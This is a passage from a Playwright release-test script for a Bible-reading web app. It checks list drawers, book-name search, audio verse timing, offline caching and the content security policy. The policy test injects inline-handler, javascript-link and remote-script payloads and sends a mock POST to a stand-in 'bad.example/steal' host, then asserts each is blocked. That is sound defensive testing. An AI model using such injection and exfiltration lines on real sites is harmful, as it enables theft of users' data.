   p.go_back();p.wait_for_function("()=>![...document.querySelectorAll('.sheet[role=dialog]')].some(e=>e.offsetHeight)");p.wait_for_timeout(200)
   assert p.evaluate('location.href')==h;assert row.is_visible(),(name,'Back left the list');assert row.evaluate(top)==t0 and abs(round(row.bounding_box()['y'])-y0)<2,(name,'the list moved after Back')
   row.click();d=dlg.filter(has_text=title).first;d.wait_for();p.wait_for_timeout(250);t0=row.evaluate(top);d.get_by_role('button',name=re.compile(button)).last.click()
   p.wait_for_function("()=>![...document.querySelectorAll('.sheet[role=dialog]')].some(e=>e.offsetHeight&&e.className==='sheet')");p.wait_for_timeout(300)
   p.go_back();dlg.filter(has_text=title).first.wait_for();p.wait_for_timeout(200);dlg.get_by_role('button',name='Close',exact=True).last.click()
   row.wait_for();p.wait_for_timeout(300);t1=row.evaluate(top);assert abs(t1-t0)<=60,(name,'the list lost its place',t0,t1)
   print('DRAWER',theme,width,ts,name,'scroll',t0,flush=True)
  def lib(start):
   for _ in range(6):
    if p.locator('.page:visible').count()==0: break
    p.locator('.page:visible').last.get_by_role('button',name=re.compile('^Back')).first.click();p.wait_for_timeout(400)
   p.get_by_role('navigation',name='Main').last.get_by_role('button',name='Library',exact=True).click();p.wait_for_timeout(300)
   p.get_by_role('button',name=re.compile(start)).last.click();p.wait_for_timeout(400)
  pg=lambda:p.locator('.page:visible').last
  lib('^People and places');tap('people',pg().locator('.tpaz').filter(has_text='Abigail'),'Abigail','^Open full profile$')
  tap('well known',pg().locator('.ppf').filter(has_text='David'),'David','^Open full profile$')
  tap('a person with a short article',pg().locator('.tpaz').filter(has_text='signatory to the covenant document of Nehemiah').first,'Abijah','^Open full profile$')
  pg().get_by_role('button',name='Places',exact=True).click();tap('places',pg().locator('.tpaz').nth(5),'Place','^Open (full )?profile$')
  lib('^Events');tap('events',pg().locator('.evr').filter(has_text='Cain kills Abel'),'Cain kills Abel','^Open full page$',('^about 3875 BC$','^Eden$','First verse','^Genesis 4:1$','And Adam had relations'))
  lib('^Things');tap('things',pg().locator('.throw').filter(has_text='Anchor'),'Anchor','^Open full page$',('Key verses|In John',))
  lib('^Topics')
  pg().get_by_role('button',name='A to Z',exact=True).click();tap('topics',pg().locator('.tpaz').filter(has_text='Abandonment'),'Abandonment','^Open full topic$',('deliberately abandon him','Jeremiah 2:13 . 7 more'))
  tap('a topic that points on',pg().locator('.tpaz').filter(has_text='Abarim'),'Abarim','^Open full topic$',('^See$',))
  lib('^Maps and journeys');tap('maps',pg().locator('.atrow').filter(has_text='Abraham’s journeys'),'Abraham’s journeys','^Open map$',('^9 stops$','^Haran$','^Genesis 11:31$'))
  pg().get_by_role('button',name='Journeys',exact=True).click();tap('journeys',pg().locator('.atrow').nth(2),'step','^Open map$')
  lib('^Most used words');tap('most used words',pg().locator('.twr').nth(2),'king','^See all 44 books$',('^2,381 times','^2 Kings$','^325$'))
  pg().get_by_role('button',name='Hebrew, Greek',exact=True).click();tap('Hebrew and Greek words',pg().locator('.twr').nth(3),'text','^See all [0-9]+ books$',('^Most in$',))
  lib('^Concordance');tap('concordance',pg().locator('.dcmain').filter(has_text='Abba'),'Abba','^See all 3 verses$',('^Greek behind it$','^Mark 14:36$','all things are possible'))
  lib('^Highlights')
  hl=p.get_by_role('button',name=re.compile('^John 3:16 . ')).last;hl.wait_for();hl.click();d=dlg.filter(has_text='John 3:16').first;d.wait_for();d.get_by_role('button',name='Open in Bible').wait_for();p.go_back();p.wait_for_timeout(300);assert hl.is_visible() and not dlg.count();print('DRAWER',theme,width,ts,'highlights',flush=True)
  for _ in range(3):
   if not p.get_by_role('navigation',name='Main').count(): p.go_back();p.wait_for_timeout(500)
  try:
   nav=p.get_by_role('navigation',name='Main').last
   nav.get_by_role('button',name=re.compile('^Journal')).click();v=p.locator('.dvtoday .dvq:visible');v.click();dlg.get_by_role('button',name='Open in Bible').wait_for();p.go_back();p.wait_for_timeout(300);assert v.is_visible() and not dlg.count();print('DRAWER',theme,width,ts,'journal',flush=True)
   nav.get_by_role('button',name='Search',exact=True).click();q=p.locator('input[type=search]:visible, [role=searchbox]:visible').first;q.fill('Nicodemus');q.press('Enter');p.wait_for_timeout(800)
   tap('search person',p.get_by_role('region',name='People').get_by_role('button',name=re.compile('^Joseph .of Arimathea')),'Joseph (of Arimathea)','^Open full profile$')
   tap('search event',p.get_by_role('region',name='Events').get_by_role('button',name=re.compile('^Jesus and Nicodemus')),'Jesus and Nicodemus','^Open full page$',('^Jerusalem$',))
   assert q.input_value()=='Nicodemus'
   if theme=='paper':
    # the photo of a place fills the drawer, with its credit under it
    dlg_ev=p.get_by_role('region',name='Events').get_by_role('button',name=re.compile('^Jesus and Nicodemus'));dlg_ev.click();dlg.get_by_text('Jerusalem',exact=True).first.click()
    f=p.locator('.lkpic.lkpl:visible');f.wait_for();fb=f.bounding_box();im=f.locator('img').bounding_box();cap=f.locator('figcaption').bounding_box()
    assert abs(fb['width']-im['width'])<2 and cap['y']>=im['y']+im['height'],(fb,im,cap);assert f.evaluate("e=>getComputedStyle(e).backgroundColor")=='rgba(0, 0, 0, 0)'
    p.go_back();p.wait_for_timeout(200);p.go_back();p.wait_for_timeout(200);assert not dlg.count()
    p.get_by_role('region',name='People').get_by_role('button',name=re.compile('^Joseph .of Arimathea')).click();dlg.get_by_role('button',name='Open full profile').last.click();p.get_by_role('button',name=re.compile('^First mention')).wait_for()
    assert not p.get_by_text('1 Samuel 1:19',exact=True).count(),'Joseph of Arimathea still has a verse about Ramah';print('Place photo and key verse are right',flush=True)
  except Exception as e: drawer_errors.append((theme,width,ts,'journal, search or photo'));print('DRAWER FAILED',theme,width,ts,'journal, search or photo',str(e)[:900].replace('\n',' '),p.locator('button:visible').evaluate_all('l=>l.slice(0,25).map(b=>b.getAttribute("aria-label")||b.textContent)'),flush=True)
  c.close()
 lists('paper',390)
 lists('dark',390,motion='no-preference')
 lists('paper',1280,800)
 lists('dark',1280,800,ts=2)
 lists('white',390,ts=2)
 # Each book shows its Hebrew or Greek name, the passage field finds a book by it, and the speaker says it.
 c=b.new_context(viewport={'width':390,'height':844},timezone_id='Asia/Manila',service_workers='block');p=c.new_page();p.set_default_timeout(20000);p.on('pageerror',lambda e:page_errors.append(str(e)))
 p.add_init_script("window.__said=[];speechSynthesis.speak=u=>__said.push(u.text+'|'+u.lang);speechSynthesis.getVoices=()=>[];localStorage.setItem('verbo-welcomed','1');");p.goto(URL,wait_until='domcontentloaded');p.locator('.hqc').get_by_role('button',name=re.compile('^(Start|Continue)$')).click();p.locator('.rtop').wait_for()
 p.locator('.rtop button[aria-label*="go to a chapter"]').first.click();d=p.locator('.sheet[aria-label="Go to passage"]');d.wait_for();q=d.locator('.pqf')
 for typed,book,line in (('Bereshit','Genesis','Hebrew: “In the beginning”'),('tehillim','Psalms','Hebrew: “Praises”'),('kata ioannen','John','Greek: “According to John”'),('apokal','Revelation','Greek: “Revelation of John”'),('בראשית','Genesis','Hebrew: “In the beginning”'),('1 sam','1 Samuel','Hebrew: a man’s name, first book')):
  q.fill(typed);t=d.locator('.bgk[data-bk="%s"]'%book);t.wait_for();assert d.locator('.bgk').count()==1,(typed,d.locator('.bgk').all_inner_texts())
  if t.get_attribute('aria-expanded')!='true': t.click()
  d.locator('.bko small',has_text=line).wait_for()
 assert d.locator('.bgab').evaluate("e=>{const r=e.getBoundingClientRect(),a=e.querySelector('svg').getBoundingClientRect();return r.right-a.right<20&&getComputedStyle(e).paddingLeft==='14px'}"),'the About row lost its spacing'
 d.get_by_role('button',name='Hear Shemuel Alef',exact=True).click();assert p.evaluate("__said.pop().endsWith('|he-IL')")
 d.locator('.bgab').click();p.locator('.bkoc:visible',has_text='Shemuel Alef').wait_for();print('Hebrew and Greek book names PASS',flush=True)
 c.close()
 # Listen: each reader has measured verse times, and the verse changes right where that reader begins it.
 FAKE_AUDIO="""window.__a=[];window.Audio=class extends EventTarget{constructor(){super();this.t=0;this.paused=true;this.duration=600;this.readyState=0;this.playbackRate=1;this._s='';__a.push(this)}
  get src(){return this._s}set src(v){this._s=v;this.t=0;this.readyState=4;setTimeout(()=>this.dispatchEvent(new Event('loadedmetadata')),20)}get currentTime(){return this.t}set currentTime(v){this.t=v}
  getAttribute(){return this._s}load(){}pause(){this.paused=true;this.dispatchEvent(new Event('pause'))}play(){this.paused=false;this.dispatchEvent(new Event('play'));this.dispatchEvent(new Event('playing'));return Promise.resolve()}};"""
 for nar,folder in (('H','hays'),('S','souer'),('G','gilbert')):
  c=b.new_context(viewport={'width':390,'height':844},timezone_id='Asia/Manila',service_workers='block');p=c.new_page();p.set_default_timeout(20000);p.on('pageerror',lambda e:page_errors.append(str(e)))
  p.add_init_script(FAKE_AUDIO+"localStorage.setItem('verbo-welcomed','1');localStorage.setItem('verbo-audio',JSON.stringify({nar:'%s'}));"%nar)
  with p.expect_response(lambda r:r.url.endswith('/data/audio/%s42.json'%nar.lower())):
   p.goto(URL,wait_until='domcontentloaded');p.locator('.hqc').get_by_role('button',name=re.compile('^(Start|Continue)$')).click();p.locator('.rtop').wait_for();p.get_by_role('button',name='Read aloud').first.click()
  p.wait_for_function("window.__a.length&&!__a[0].paused");p.wait_for_timeout(400);assert '/'+folder+'/' in p.evaluate("__a[0].src")
  T=json.loads((ROOT/('data/audio/%s42.json'%nar.lower())).read_text())['1'];assert len(T)==51 and T==sorted(T)
  for v in (2,18,29,51):
   for t,want in ((T[v-1]/10-.3,v-1),(T[v-1]/10+.1,v)):
    p.evaluate("t=>{__a[0].t=t;__a[0].dispatchEvent(new Event('timeupdate'))}",t);p.wait_for_function("w=>navigator.mediaSession.metadata&&navigator.mediaSession.metadata.title==='John 1:'+w",arg=want)
  if nar=='G':
   p.locator('.rtop button[aria-label*="go to a chapter"]').first.click();p.locator('.sheet[aria-label="Go to passage"] .pqf').fill('Judges 17');p.get_by_role('button',name='Go to Judges 17').click()
   p.wait_for_function("__a[0].src.includes('/hays/BSB_07_Jdg_017_H')");p.get_by_text('has the wrong chapter. Playing Hays').wait_for()
  c.close()
 print('Listen follows each reader at the measured times PASS',flush=True)
 # The policy lets the app work, and stops code or connections slipped into the page.
 assert not csp_hits,csp_hits[:5]
 c=b.new_context(viewport={'width':390,'height':844},timezone_id='Asia/Manila',service_workers='block');p=c.new_page();p.set_default_timeout(20000);asked=[];p.on('request',lambda r:asked.append(r) if 'bad.example' in r.url else None)
 p.add_init_script("localStorage.setItem('verbo-welcomed','1');");p.goto(URL,wait_until='domcontentloaded');p.locator('.hqc').wait_for()
 r=p.evaluate("""async()=>{window.__bad=0;const d=document.createElement('div');document.body.append(d);d.innerHTML='<img src="data:,x" onerror="window.__bad++"><img src="https://bad.example/i.png?x=1"><a id="xj" href="javascript:window.__bad++">x</a><iframe src="https://bad.example/f"></iframe>';
  const s=document.createElement('script');s.textContent='window.__bad++';document.body.append(s);const t=document.createElement('script');t.src='https://bad.example/a.js';document.body.append(t);d.querySelector('#xj').click();
  let sent=true;try{await fetch('https://bad.example/steal',{method:'POST',body:'notes'})}catch(e){sent=false}
  await new Promise(r=>setTimeout(r,600));d.remove();return [window.__bad,sent]}""")
 assert r==[0,False],r;asked=[(u.url,u.failure) for u in asked];assert all('csp' in str(w).lower() for _,w in asked),asked;print('Content security policy stops slipped-in code and connections PASS',flush=True)
 csp_hits.clear();c.close()
 # The Study drawer still opens with one tap, at its usual height and motion.
 c=b.new_context(viewport={'width':390,'height':844},timezone_id='Asia/Manila',service_workers='block');p=c.new_page();p.set_default_timeout(20000);p.on('pageerror',lambda e:page_errors.append(str(e)))
 p.add_init_script("localStorage.setItem('verbo-welcomed','1');");p.goto(URL,wait_until='domcontentloaded');p.locator('.hqc').get_by_role('button',name=re.compile('^(Start|Continue)$')).click();p.locator('.rtop').wait_for()
 p.locator('.reader-scroll [data-v], [data-v]:visible').nth(2).click();p.locator('.act:visible',has_text='Study').click();d=p.locator('.sheet[aria-label=Study]:visible');d.wait_for()
 assert d.evaluate("e=>[getComputedStyle(e).animationName,getComputedStyle(e).animationDuration]")==['vbrise','0.32s'];p.wait_for_timeout(500);assert abs(d.bounding_box()['height']-844*.88)<3
 p.go_back();d.wait_for(state='hidden');p.locator('.rtop').wait_for();print('The Study drawer opens with one tap',flush=True)
 c.close()
 assert not drawer_errors,drawer_errors
 # Run with the real service worker, not an interception or mock. Read an
 # actual locally-cached chapter after going offline and reload the app.
 c=b.new_context(viewport={'width':390,'height':844},timezone_id='Asia/Manila',service_workers='allow')
 p=c.new_page()
 p.clock.set_fixed_time(FIXED_DATE)
 p.add_init_script("localStorage.setItem('verbo-theme','dark');localStorage.setItem('verbo-welcomed','1');")
 p.goto(URL,wait_until='domcontentloaded'); p.locator('.hqc').wait_for()
 p.wait_for_function("navigator.serviceWorker.controller !== null",timeout=60000)
 p.wait_for_function("""async () => Boolean(await caches.match(new URL('data/bsb/42.json', location.href)))""",timeout=90000)
 c.set_offline(True)
 p.reload(wait_until='domcontentloaded')
 p.locator('.hqc').get_by_role('button',name='Start',exact=True).click()
 p.locator('.rtop').wait_for(timeout=15000)
 p.get_by_text('In the beginning was the Word',exact=False).first.wait_for(timeout=15000)
 print('Actual service-worker cache: reload and read John 1 offline PASS',flush=True)
 c.close()
 assert not page_errors, page_errors
 assert not csp_hits, csp_hits[:5]
 b.close()
server.shutdown()
site.cleanup()
print('All browser release checks passed',flush=True)
